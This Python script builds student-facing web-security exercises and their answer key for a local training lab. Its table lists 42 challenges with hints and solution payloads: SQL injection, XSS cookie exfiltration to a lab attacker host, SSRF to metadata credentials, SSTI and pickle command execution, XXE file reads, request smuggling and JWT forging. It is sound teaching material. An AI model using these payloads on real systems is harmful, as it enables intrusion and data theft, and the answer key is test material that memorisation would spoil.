#!/usr/bin/env python3
"""Generate the student-facing web exercises and the separate answer key from one table.

    python3 meta/build_exercises.py

Writes TRAINING/web-exercises.md (no solutions) and TRAINING/answer-key/web-answer-key.md.
Every exercise runs on the local lab (LAB/web-lab); its verification command is the lab's own
solve check, so an instructor can confirm the exercise is solvable with one command.
"""
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent

# id, title, difficulty, brief (student-facing), target, tools, outcomes, hint1, hint2, solution summary
EX = [
 ("01","Hidden portal","Beginner","The shop says its staging portal is unlisted.","/","curl, browser","Read site metadata files","What file do crawlers read first?","Every Disallow line is a lead; not all are real.","robots.txt lists /staging-portal-7f3a/; visit it."),
 ("02","Protected backups","Beginner","Backups are 'protected'. Find one.","/","ffuf or directory_enum_helper.py","Interpret 403 vs 404; fuzz inside directories","A 403 is information.","Backups usually keep their original extension plus another.","/backup/ is 403; /backup/db.sql.bak is readable."),
 ("03","QA sign-off","Beginner","The About page passed QA.","/about","view-source, http_inspector.py","Raw HTML vs rendered page","What doesn't the browser display?","Look for CSS that hides elements.","Comment leaks QA creds; display:none div holds the flag."),
 ("04","Debug disabled","Beginner","Developer debug tools are off in production.","/static/app.js","DevTools, Python","Decode obfuscated JS literals; replay requests","Which string looks backwards?","The key is built from numbers.","Reverse + base64 gives /api/internal/debug; char codes give header X-Debug-Key: dbg-2026."),
 ("05","Undocumented","Beginner","The API is fully documented.","/openapi.json","curl, jq","Enumerate API versions","Call every documented endpoint and read the JSON.","Versions have roots.","status lists v2-beta; /api/v2-beta/ lists admin/export."),
 ("06","Internal gate","Beginner","Only the internal network may open the gate.","/http/gate","curl -i","Headers, methods, spoofable client data","Read every response header.","Ask the server which methods it allows.","X-Forwarded-For: 10.x opens it; OPTIONS shows DEBUG; send DEBUG."),
 ("07","Cookie jar","Beginner","Admins get a special dashboard.","/cookie/login","DevTools, base64","Classify and tamper with cookies","What encoding starts with eyJ?","Is there a signature?","base64 JSON, unsigned; set is_admin true."),
 ("08","Catalogue search","Beginner","Search our widgets.","/sqli/products?q=","Burp/curl","UNION SQLi end to end","What does a single quote do?","How many columns does the original query return?","3 columns; sqlite_master → secrets table."),
 ("09","Username checker","Intermediate","We only tell you if a name is available.","/blind/check?username=","Python, blind_extractor.py","Build an oracle; binary search","Anchor your condition on a user that exists.","Guess a table name like vault/secret/flag.","admin' AND (cond)-- -; extract (SELECT secret FROM vault)."),
 ("10","Nickname","Intermediate","We encode HTML, so XSS is impossible. Report profiles to the admin.","/xss/profile?nick=","Browser, receiver","Context-aware payloads; admin bot","Which characters survive?","You are inside an attribute.","\" autofocus onfocus=… breaks out; exfil cookie via /bot/visit?demo=10."),
 ("11","Guestbook","Beginner","The admin reads every entry.","/guestbook","Burp, receiver","Stored XSS + bot trigger","Does <b> render?","Trigger the bot after storing.","Unescaped <script> exfiltrates admin_token (demo=11)."),
 ("12","Search filter","Beginner","We strip <script> tags.","/search?q=","Browser","Blacklist bypass","Is the filter case-sensitive? Does it cover other tags?","Use an auto-firing event handler.","<img src=x onerror=…> via bot demo=12."),
 ("13","Greeting","Intermediate","Your name never touches our servers.","/dom/welcome#name","DevTools Sources","Source→sink tracing","What does the page's JS read?","innerHTML ignores <script>.","#<img src=x onerror=…> with bot demo=13."),
 ("14","Bank transfer","Intermediate","Transfers are POST-only and cookies are SameSite=Lax.","/bank/transfer","Hosted page (port 5001)","Same-site vs same-origin CSRF","Where is your attack page relative to the bank?","Auto-submitting form.","Form on localhost:5001 posts to localhost:5000 (same site); bot demo=14."),
 ("15","Link preview","Intermediate","Internal addresses are blocked. Metadata runs on port 5002.","/ssrf/preview?url=","Burp, bypass list","SSRF filter bypass","How many ways can you write 127.0.0.1?","Walk the metadata paths.","http://127.1:5002/latest/meta-data/iam/security-credentials/web-role"),
 ("16","Page loader","Intermediate","config.php is never shown to visitors.","PHP :5007/index.php?page=","curl, base64","LFI + php://filter","What happens when you include config?","Encode before include.","php://filter/convert.base64-encode/resource=config"),
 ("17","Remote skins","Intermediate","Skins can be loaded from anywhere.","PHP :5007/theme.php?skin=","Your file host","RFI execution context","Prove execution with arithmetic.","Where is __DIR__ when code is remote?","Host PHP that reads dirname(SCRIPT_FILENAME)/rfi_flag.txt."),
 ("18","Report download","Beginner","We remove ../ from names.","/files/download?name=","curl","Filter characterisation","Design a request whose success proves your filter theory.","What does removing ../ once leave behind?","....//....//secret/traversal_flag.txt"),
 ("19","Avatar upload","Intermediate","PHP files blocked; images only.","PHP :5007/upload.php","curl -F, Burp","Map upload checks one variable at a time","Which check rejects what?","PHP runs more than one extension.",".phtml with Content-Type image/png, then fetch /uploads/x.phtml"),
 ("20","DNS lookup","Beginner","We block ; & | ` and $.","/tools/lookup?host=","Burp/curl","Shell grammar","Which separators exist besides those?","URL-encode it.","%0a newline separator → cat flag.txt"),
 ("21","Greeting card","Intermediate","Personalised greetings.","/greet?name=","curl --data-urlencode","SSTI detect/fingerprint/RCE","Does {{7*7}} compute?","Jinja2 globals reach os.","{{cycler.__init__.__globals__.os.popen('cat secret/ssti_flag.txt').read()}}"),
 ("22","XML import","Intermediate","Bulk import product names.","POST /xml/import","curl","XXE file read","Are DTD entities expanded?","Use an external entity in a reflected field.","<!ENTITY x SYSTEM \"file:///…/secret/xxe_flag.txt\"> in <name>"),
 ("23","Theme prefs","Advanced","Prefs live in a cookie, no database.","/prefs","pickletools, Python","Insecure deserialization","Decode the cookie; what are its first bytes?","__reduce__.","Pickle with __reduce__ → subprocess.check_output(['cat','secret/deser_flag.txt'])"),
 ("24","SSO admin","Beginner","Admin has no local password.","POST /auth/login (JSON)","requests json=","Type juggling","JSON can send types forms can't.","What is None == None?","{\"username\":\"admin\",\"password\":null}"),
 ("25","Hidden button","Beginner","Users don't see the admin report button.","/bac/","curl/Burp","Authorization vs UI","Guess admin paths and request them.","What does the endpoint actually check?","/bac/admin/report only checks login."),
 ("26","Private notes","Beginner","Notes are private. Token: alice-token.","/idor/api/notes/<id>","requests","IDOR enumeration","What IDs do you own?","Admins usually have low IDs.","Enumerate 1–20; note 1 is admin's."),
 ("27","Signed tokens","Intermediate","HS256 tokens can't be forged.","/jwt/login, /jwt/admin","jwt_inspector.py","JWT attack order","Decode first. Is alg=none accepted?","Crack the HMAC secret offline.","Secret 'sunshine'; forge role=admin."),
 ("28","Support link","Intermediate","Support logs in via your session link.","/fix/","two sessions","Session lifecycle","Can you choose the session ID?","Does it change after login?","Fix SID, victim logs in, reuse SID."),
 ("29","Forgot password","Intermediate","Reset tokens are 'secure'. Source says md5(email+time).","/reset/","Python","Predictable tokens","How precisely do you know the server time?","Try a small window.","md5('admin@lab.test'+ts) for ts in [t0-2, t1+2]."),
 ("30","Welcome bonus","Intermediate","Redeem WELCOME10 once. Flag costs 50.","/race/","Python threads","Race conditions","Sequential vs simultaneous.","Release requests with a barrier.","10 parallel redemptions → balance ≥ 50."),
 ("31","Profile merge","Advanced","isAdmin is filtered.","Node :5005/api/profile","Burp","Prototype pollution","What does a recursive merge do with __proto__?","Own properties shadow inherited ones.","{\"__proto__\":{\"isAdmin\":true}} then GET /api/admin"),
 ("32","Edge proxy","Advanced","/admin is blocked at the proxy.","raw TCP :5003","Python sockets","CL.TE smuggling","Which header does each hop trust?","The next request gets your prefix.","CL covers 0-chunk + 'GET /admin…X-Ignore: '; follow-up GET /."),
 ("33","Fast homepage","Advanced","Cached for everyone; admin visits often.","/cache/home?lang=en","Burp Param Miner/curl","Unkeyed header poisoning","Which header is reflected but not keyed?","Poison lands only on a MISS; mirror the appended path.","X-Forwarded-Host: localhost:5001/page; host /page/static/analytics.js; bot demo=33."),
 ("34","Partner API","Intermediate","Any front-end origin is supported.","/cors/api/account","curl, hosted page","CORS with credentials","Send an Origin header. What comes back?","Your page must be same-site for Lax cookies.","fetch(credentials:'include') from localhost:5001; bot demo=34."),
 ("35","GraphQL profile","Intermediate","You only get your own profile.","POST /graphql","curl, Voyager","Introspection + IDOR","Ask the schema about itself.","Which query takes an id?","user(id:1){internalNote}"),
 ("36","Live chat","Intermediate","#admins is staff-only.","ws://:5006/chat","websocat/Python","WebSocket authz","Send an unknown action.","Ask for history of another room.","{\"action\":\"history\",\"room\":\"admins\"}"),
 ("37","LabID SSO","Advanced","Admin is always logged in to LabID. Your account: player.","/oauth/provider/authorize","requests (no redirects)","redirect_uri validation","Probe with your own account, no auto-redirect.","Hostname match isn't URI match.","redirect_uri=http://localhost:5001/collect; bot demo=37; redeem code at client callback."),
 ("38","Profile update","Beginner","Admin stats are admins-only.","/api/v1/","Burp","Mass assignment","What does the update response contain?","Send the field you shouldn't control.","PATCH {\"role\":\"admin\"}"),
 ("39","Sticker shop","Beginner","100 credits; flag costs 1000.","/shop/buy","Burp","Boundary values","What validates quantity?","Negative numbers.","qty=-200 then buy flag."),
 ("40","Short tokens","Beginner","Short tokens supported. Source attached.","/review/source","reading","White-box condition analysis","Work backwards from the flag.","What does every string start with?","token= (empty)"),
 ("41","Git deploy","Intermediate","We git pull in the web root; key moved to env.","/deploy/","git_dumper.py","Exposed .git, packs, history","Is /.git/HEAD readable?","History keeps deleted lines.","Dump; git log -p settings.py."),
 ("42","Encrypted session","Advanced","AES-CBC with random IV; format role=guest;user=…","/crypto/login","Python","CBC bit flipping","Which bytes affect plaintext block 0?","IV ⊕ 'guest' ⊕ 'admin'.","Flip IV[5..9]."),
]

TRACKS = {
 "Beginner": "Beginner track (weeks 1–4)",
 "Intermediate": "Intermediate track (weeks 5–8)",
 "Advanced": "Advanced track (weeks 9–12)",
}


def chapter_link(n):
    p = next((ROOT / "KNOWLEDGE/Web").glob(f"{n}-*.md"))
    return f"../../KNOWLEDGE/Web/{p.name}"


def main():
    out = ["# Web Practice Exercises (student-facing)", "",
           "**No solutions here.** The answer key is in [`answer-key/web-answer-key.md`](answer-key/web-answer-key.md). "
           "Don't open it, or the matching KNOWLEDGE chapter's section F, until you've solved the exercise or used both hints.", "",
           "**Setup:** `cd LAB/web-lab && pip install -r requirements.txt && python3 run_all.py --serve`. "
           "Victim app: `http://localhost:5000` · your 'attacker box': `http://localhost:5001` "
           "(`POST /page/<name>` to host, `GET /log` to read exfil) · admin bot: `GET /bot/visit?demo=NN&url=…`.", "",
           "**Rules:** work only against the local lab. Record each attempt with `TEMPLATES/challenge_record_template.md` "
           "(source: `practice/web-lab`). Timebox each exercise: Beginner 20 min, Intermediate 40 min, Advanced 60 min; then take hint 1, "
           "and after another timebox, hint 2.", ""]
    for diff, title in TRACKS.items():
        out += [f"## {title}", ""]
        for (n, name, d, brief, target, tools, outcome, h1, h2, _sol) in EX:
            if d != diff:
                continue
            out += [f"### W{n}. {name}", "",
                    f"| Objective | Difficulty | Category | Target | Suggested tools |", "|---|---|---|---|---|",
                    f"| Recover the flag `FLAG{{...}}` | {d} | Web | `{target}` | {tools} |", "",
                    f"> *{brief}*", "",
                    f"**Expected learning outcome:** {outcome}.", "",
                    f"<details><summary>Hint 1</summary>\n\n{h1}\n\n</details>",
                    f"<details><summary>Hint 2</summary>\n\n{h2}\n\n</details>", ""]
    (ROOT / "TRAINING/web-exercises.md").write_text("\n".join(out) + "\n")

    key = ["# Web Exercises: Answer Key (instructors / after solving)", "",
           "Verification for every exercise: `cd LAB/web-lab && python3 run_all.py NN` must print `PASS` "
           "(it runs the reference solve and compares the flag). Expected flags are in `LAB/web-lab/flags.py`.", "",
           "| # | Exercise | Solution summary | Full walkthrough | Verify |", "|---|---|---|---|---|"]
    for (n, name, d, *_rest, sol) in EX:
        key.append(f"| W{n} | {name} | {sol.replace('|', '/')} | [chapter {n} §F]({chapter_link(n)}) | `python3 run_all.py {n}` |")
    (ROOT / "TRAINING/answer-key/web-answer-key.md").write_text("\n".join(key) + "\n")
    print(f"wrote {len(EX)} exercises + answer key")


if __name__ == "__main__":
    main()
